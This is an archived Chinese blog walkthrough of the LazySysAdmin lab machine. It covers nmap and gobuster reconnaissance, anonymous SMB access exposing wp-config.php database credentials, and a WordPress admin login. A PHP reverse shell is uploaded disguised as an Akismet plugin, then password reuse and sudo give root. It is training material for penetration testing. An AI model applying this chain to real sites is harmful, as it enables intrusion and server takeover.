---
title: Lazysysadmin
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/24/lazysysadmin
published_at: '2026-08-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: Lazysysadmin 扫描发现主机： sudo nmap -sn 192.1…
license: 版权归原作者所有
content_hash: sha256:c5716fa1b2c9b58df2924bb799365be27ff13e69b641019cd8641d727b357678
---

> **原文标题**：Lazysysadmin
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/24/lazysysadmin>
> **发布日期**：2026-08-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月24日2026年8月24日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# Lazysysadmin

扫描发现主机：

```bash
sudo nmap -sn 192.168.98.136/24

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sn 192.168.98.136/24
```

192.168.98.138

详细信息扫描：

```bash
sudo nmap --min-rate 10000 192.168.98.138

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap --min-rate 10000 192.168.98.138
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-24 09:33 -0400
Nmap scan report for 192.168.98.138
Host is up (0.0011s latency).
Not shown: 994 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3306/tcp open  mysql
6667/tcp open  irc
MAC Address: 00:0C:29:FB:E7:CF (VMware)

Nmap done: 1 IP address (1 host up) scanned in 0.92 seconds
```

常规端口80，22，多了mysql，sbm：139/tcp open netbios-ssn

6667/tcp open irc

80：

![image-20260824203640008](./images/02.webp)

尝试目录扫描：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u 192.168.98.138 -t 64
└─$ gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u 192.168.98.138 -t 64
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.98.138
[+] Method:                  GET
[+] Threads:                 64
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
wordpress            (Status: 301) [Size: 319] [--> http://192.168.98.138/wordpress/]
test                 (Status: 301) [Size: 314] [--> http://192.168.98.138/test/]
wp                   (Status: 301) [Size: 312] [--> http://192.168.98.138/wp/]
apache               (Status: 301) [Size: 316] [--> http://192.168.98.138/apache/]
old                  (Status: 301) [Size: 313] [--> http://192.168.98.138/old/]
javascript           (Status: 301) [Size: 320] [--> http://192.168.98.138/javascript/]
phpmyadmin           (Status: 301) [Size: 320] [--> http://192.168.98.138/phpmyadmin/]
```

大致得知是基于wordpress的架构，

都报301，但是有个smb服务。**NetBIOS** (Network Basic Input/Output System) 是一种较早期的局域网 (LAN) API，主要用于让局域网内的计算机互相发现、通信和共享资源。可以认为是ftp的形式。

**SMB 就是让局域网内的电脑能够像访问本地硬盘一样，去访问另一台电脑上的文件夹或打印机的“翻译官”和“搬运工**

使用sbmclient:

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo smbclient -L 192.168.98.138
Password for [WORKGROUP\root]:

    Sharename       Type      Comment
    ---------       ----      -------
    print$          Disk      Printer Drivers
    share$          Disk      Sumshare
    IPC$            IPC       IPC Service (Web server)
Reconnecting with SMB1 for workgroup listing.

    Server               Comment
    ---------            -------

    Workgroup            Master
    ---------            -------
    WORKGROUP

┌──(kali㉿kali)-[~/Desktop]
└─$
```

提示输入密码，直接回车，发现share是无需密码的。尝试登录吧：

```bash
sudo smbclient '\\192.168.98.138\share$'

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo smbclient '\\192.168.98.138\share$'
Password for [WORKGROUP\root]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Aug 15 07:05:52 2017
  ..                                  D        0  Mon Aug 14 08:34:47 2017
  wordpress                           D        0  Tue Aug 15 07:21:08 2017
  Backnode_files                      D        0  Mon Aug 14 08:08:26 2017
  wp                                  D        0  Tue Aug 15 06:51:23 2017
  deets.txt                           N      139  Mon Aug 14 08:20:05 2017
  robots.txt                          N       92  Mon Aug 14 08:36:14 2017
  todolist.txt                        N       79  Mon Aug 14 08:39:56 2017
  apache                              D        0  Mon Aug 14 08:35:19 2017
  index.html                          N    36072  Sun Aug  6 01:02:15 2017
  info.php                            N       20  Tue Aug 15 06:55:19 2017
  test                                D        0  Mon Aug 14 08:35:10 2017
  old                                 D        0  Mon Aug 14 08:35:13 2017

        3029776 blocks of size 1024. 1437612 blocks available
smb: \>
```

这三个文件是值得下载下来看看的：`

```bash
deets.txt                           N      139  Mon Aug 14 08:20:05 2017
  robots.txt                          N       92  Mon Aug 14 08:36:14 2017
  todolist.txt
```

把我们感兴趣的文件下载下来，比如wordpress的配置文件，robotst.txt这些：

```bash
smb: \wordpress\> ls
  .                                   D        0  Tue Aug 15 07:21:08 2017
  ..                                  D        0  Tue Aug 15 07:05:52 2017
  wp-config-sample.php                N     2853  Wed Dec 16 04:58:26 2015
  wp-trackback.php                    N     4513  Fri Oct 14 15:39:28 2016
  wp-admin                            D        0  Wed Aug  2 17:02:02 2017
  wp-settings.php                     N    16200  Thu Apr  6 14:01:42 2017
  wp-blog-header.php                  N      364  Sat Dec 19 06:20:28 2015
  index.php                           N      418  Tue Sep 24 20:18:11 2013
  wp-cron.php                         N     3286  Sun May 24 13:26:25 2015
  wp-links-opml.php                   N     2422  Sun Nov 20 21:46:30 2016
  readme.html                         N     7413  Mon Dec 12 03:01:39 2016
  wp-signup.php                       N    29924  Tue Jan 24 06:08:42 2017
  wp-content                          D        0  Mon Aug 21 06:07:27 2017
  license.txt                         N    19935  Mon Jan  2 12:58:42 2017
  wp-mail.php                         N     8048  Wed Jan 11 00:13:43 2017
  wp-activate.php                     N     5447  Tue Sep 27 17:36:28 2016
  .htaccess                           H       35  Tue Aug 15 07:40:13 2017
  xmlrpc.php                          N     3065  Wed Aug 31 12:31:29 2016
  wp-login.php                        N    34327  Fri May 12 13:12:46 2017
  wp-load.php                         N     3301  Mon Oct 24 23:15:30 2016
  wp-comments-post.php                N     1627  Mon Aug 29 08:00:32 2016
  wp-config.php                       N     3703  Mon Aug 21 05:25:14 2017
  wp-includes                         D        0  Wed Aug  2 17:02:03 2017
```

差不多下载这些：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ ls
deets.txt  info.php  robots.txt  todolist.txt  wp-config.php

┌──(kali㉿kali)-[~/Desktop]
└─$ ls
deets.txt  info.php  robots.txt  todolist.txt  wp-config.php

┌──(kali㉿kali)-[~/Desktop]
└─$ cat deets.txt
CBF Remembering all these passwords.

Remember to remove this file and update your password after we push out the server.

Password 12345

┌──(kali㉿kali)-[~/Desktop]
└─$ cat info.php
<?php
phpinfo();
?>

┌──(kali㉿kali)-[~/Desktop]
└─$ cat robots.txt
User-agent: *
Disallow: /old/
Disallow: /test/
Disallow: /TR2/
Disallow: /Backnode_files/
```

得到一个Password 12345

wb-config.php:

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ cat wp-config.php
<?php
/**
 * The base configuration for WordPress
 *
 * The wp-config.php creation script uses this file during the
 * installation. You don't have to use the web site, you can
 * copy this file to "wp-config.php" and fill in the values.
 *
 * This file contains the following configurations:
 *
 * * MySQL settings
 * * Secret keys
 * * Database table prefix
 * * ABSPATH
 *
 * @link https://codex.wordpress.org/Editing_wp-config.php
 *
 * @package WordPress
 */

// ** MySQL settings - You can get this info from your web host ** //
/** The name of the database for WordPress */
define('DB_NAME', 'wordpress');

/** MySQL database username */
define('DB_USER', 'Admin');

/** MySQL database password */
define('DB_PASSWORD', 'TogieMYSQL12345^^');

/** MySQL hostname */
define('DB_HOST', 'localhost');

/** Database Charset to use in creating database tables. */
define('DB_CHARSET', 'utf8');

/** The Database Collate type. Don't change this if in doubt. */
define('DB_COLLATE', '');

/**#@+
 * Authentication Unique Keys and Salts.
 *
 * Change these to different unique phrases!
 * You can generate these using the {@link https://api.wordpress.org/secret-key/1.1/salt/ WordPress.org secret-key service}
 * You can change these at any point in time to invalidate all existing cookies. This will force all users to have to log in again.
 *
 * @since 2.6.0
 */

define('AUTH_KEY',         'SAq-)W,-K9tFcW(=?ro4SJ5)R.mx%+@KL-I@PB{<-i>g3n^1|E<-uN|}F;:PbMYJ');
define('SECURE_AUTH_KEY',  'u .o%Ld%m27waNqK+*`~&j6~v!d7vI|OwA|hd8%r#ri_`WRIcCN-KiTSWmk)1;xG');
define('LOGGED_IN_KEY',    'iX^NN~N7R5Mdmeh:$iLY60r~K[)^f5vk`wGDO30r8Ns)gA17FRt2|$#S!Lq@-<|`');
define('NONCE_KEY',        ',_xAk=+)B7f_a|#J44}qWca!=`s4{C2.Xe>sY%4Ybd5*3z9WRH-ysm=.|Gm^McvU');
define('AUTH_SALT',        '(:^<BWwzWYx ,f^9anxD,+V+2-&,VJ@@)U7CSzjv_MvD67>?05ihCG]Q1K:_7Xsa');
define('SECURE_AUTH_SALT', 'ud]}}0rWRMGZ+a`Hky G7|i|+c7YyH4=l#5{/1R=|]PYrOmN{&0JuqkO=o5vyGg5');
define('LOGGED_IN_SALT',   '=M_DRp%vGmijIhl%K!(v>:,*RR<cl9ahav%{q`&I/0HD/$W/LK:mxR37PKh?Zzi8');
define('NONCE_SALT',       'ABOgE>G:U;Q/hO^>jBG5e96OL6+{=mV,|2S~c,~dhVa!E/&Q[Mc8#IgVTuXAI}sY');

;

/**#@-*/

/**
 * WordPress Database Table prefix.
 *
 * You can have multiple installations in one database if you give each
 * a unique prefix. Only numbers, letters, and underscores please!
 */
$table_prefix  = 'wp_';

/**
 * For developers: WordPress debugging mode.
 *
 * Change this to true to enable the display of notices during development.
 * It is strongly recommended that plugin and theme developers use WP_DEBUG
 * in their development environments.
 *
 * For information on other constants that can be used for debugging,
 * visit the Codex.
 *
 * @link https://codex.wordpress.org/Debugging_in_WordPress
 */
define('WP_DEBUG', false);

/* That's all, stop editing! Happy blogging. */

/** Absolute path to the WordPress directory. */
if ( !defined('ABSPATH') )
    define('ABSPATH', dirname(__FILE__) . '/');

/* Dynamic site URL added by Togie */
$currenthost = "http://".$_SERVER['HTTP_HOST'];
$currentpath = preg_replace('@/+$@','',dirname($_SERVER['SCRIPT_NAME']));
$currentpath = preg_replace('/\/wp.+/','',$currentpath);
define('WP_HOME',$currenthost.$currentpath);
define('WP_SITEURL',$currenthost.$currentpath);
define('WP_CONTENT_URL', $currenthost.$currentpath.'/wp-content');
define('WP_PLUGIN_URL', $currenthost.$currentpath.'/wp-content/plugins');
define('DOMAIN_CURRENT_SITE', $currenthost.$currentpath );
@define('ADMIN_COOKIE_PATH', './');

/** Sets up WordPress vars and included files. */
require_once(ABSPATH . 'wp-settings.php');

┌──(kali㉿kali)-[~/Desktop]
└─$
```

看到了我们感兴趣的东西：

```bash
/** MySQL database username */
define('DB_USER', 'Admin');

/** MySQL database password */
define('DB_PASSWORD', 'TogieMYSQL12345^^');
```

大胆尝试，拿去登录后台：

![image-20260824210110541](./images/03.webp)

哦呦，确实进入后台：

![image-20260824210128995](./images/04.webp)

尝试从插件上传这边，上传反弹shell：

可以去：[php-reverse-shell | pentestmonkey](https://pentestmonkey.net/tools/web-shells/php-reverse-shell)

解压之后，修改ip和端口，在反弹shell的文件注释上加上插件信息：

```bash
/*
Plugin Name: Akismet Anti-Spam
Plugin URI: https://akismet.com/
Description: Used by millions, Akismet is quite possibly the best way in the world to <strong>protect your blog from spam</strong>. It keeps your site protected even while you sleep. To get started: activate the Akismet plugin and then go to your Akismet Settings page to set up your API key.
Version: 3.3.3
Author: Automattic
Author URI: https://automattic.com/wordpress-plugins/
License: GPLv2 or later
Text Domain: akismet
*/
```

当然要生成zip文件：

```bash
┌──(kali㉿kali)-[~/Desktop/php-reverse-shell-1.0]
└─$ cp php-reverse-shell.php shell.php

┌──(kali㉿kali)-[~/Desktop/php-reverse-shell-1.0]
└─$ ls
CHANGELOG  COPYING.GPL  COPYING.PHP-REVERSE-SHELL  php-reverse-shell.php  shell.php

┌──(kali㉿kali)-[~/Desktop/php-reverse-shell-1.0]
└─$ zip shell.zip shell.php
  adding: shell.php (deflated 58%)

┌──(kali㉿kali)-[~/Desktop/php-reverse-shell-1.0]
└─$ ls
CHANGELOG  COPYING.GPL  COPYING.PHP-REVERSE-SHELL  php-reverse-shell.php  shell.php  shell.zip

┌──(kali㉿kali)-[~/Desktop/php-reverse-shell-1.0]
└─$ file shell.zp
shell.zp: cannot open `shell.zp' (No such file or directory)

┌──(kali㉿kali)-[~/Desktop/php-reverse-shell-1.0]
└─$ file shell.zip
shell.zip: Zip archive data, made by v3.0 UNIX, extract using at least v2.0, last modified Aug 24 2026 10:09:18, uncompressed size 5848, method=deflate
```

上传，安装：

![image-20260824211156592](./images/05.webp)

之后，先监听，在网页端访问插件相应的路径：

```bash
http://192.168.98.138/wordpress/wp-content/plugins/webshell/shell.php
```

webshell/shell.php就是对应压缩包，压缩包里面对应的。

![image-20260824211932460](./images/06.webp)

```bash
$ whoami
www-data
$ pwd
/
$ hostname
LazySysAdmin
$
```

没问题，看看Python

```bash
ind -name python 2>/dev/null
./etc/apparmor.d/abstractions/python
./etc/python
./usr/bin/python
./usr/share/gcc-4.8/python
./usr/share/lintian/overrides/python
./usr/share/javascript/codemirror/mode/python
./usr/share/python
./usr/share/bash-completion/completions/python
./usr/share/doc/python
./usr/lib/python2.7/dist-packages/twisted/python
./var/lib/python
```

那就提升交互性：

```bash
$ python -c 'import pty;pty.spawn("/bin/bash")'
www-data@LazySysAdmin:/$ whoami
whoami
www-data
www-data@LazySysAdmin:/$
```

查看权限：

```bash
sudo -l
```

![image-20260824212308657](./images/07.webp)

要密码，前面收集到”12345″这个密码，还有”TogieMYSQL12345^^”

```bash
www-data@LazySysAdmin:/$ sudo -l
sudo -l
[sudo] password for www-data: 12345

Sorry, try again.
[sudo] password for www-data: TogieMYSQL12345^^

Sorry, try again.
[sudo] password for www-data:

Sorry, try again.
sudo: 3 incorrect password attempts
```

两个都不对，看看家目录有哪些用户：

```bash
www-data@LazySysAdmin:/$ ls /home
ls /home
togie
```

togie这个用户，不妨尝试拿TogieMYSQL12345^^和12345这两个密码去ssh登录：

![image-20260824213217510](./images/08.webp)

查看权限：

```bash
togie@LazySysAdmin:~$ sudo -l
[sudo] password for togie:
Matching Defaults entries for togie on LazySysAdmin:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User togie may run the following commands on LazySysAdmin:
    (ALL : ALL) ALL
togie@LazySysAdmin:~$
```

权限很高，不用我们想办法去提权了：

```bash
root@LazySysAdmin:~# clear

root@LazySysAdmin:~# whoami
root
root@LazySysAdmin:~# hostname
LazySysAdmin
root@LazySysAdmin:~#

root@LazySysAdmin:~# cat /root/proof.txt
WX6k7NJtA8gfk*w5J3&T@*Ga6!0o5UP89hMVEQ#PT9851

Well done :)

Hope you learn't a few things along the way.

Regards,

Togie Mcdogie

Enjoy some random strings

WX6k7NJtA8gfk*w5J3&T@*Ga6!0o5UP89hMVEQ#PT9851
2d2v#X6x9%D6!DDf4xC1ds6YdOEjug3otDmc1$#slTET7
pf%&1nRpaj^68ZeV2St9GkdoDkj48Fl$MI97Zt2nebt02
bhO!5Je65B6Z0bhZhQ3W64wL65wonnQ$@yw%Zhy0U19pu
root@LazySysAdmin:~#
```

## 总结

靶机整体不难，主要是加深对于wordfpress这类CMS的渗透流程。包括登录路径（/wordpress/wb-admin）和插件路径/wb-content/puglins/xxx/xxx)。查考smbclient工具的使用及其smb的了解，”\ip\usrname”这类理解，考察对于基本端口信息扫描的nmap的使用，wordpress插件找反弹shell的使用，反弹shell的使用。

[Lazysysadmin](https://grrchmy.cn/2026/08/24/lazysysadmin/)
<https://grrchmy.cn/2026/08/24/lazysysadmin/>

作者
:   清屿

发布于
:   2026年8月24日

更新于
:   2026年8月24日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
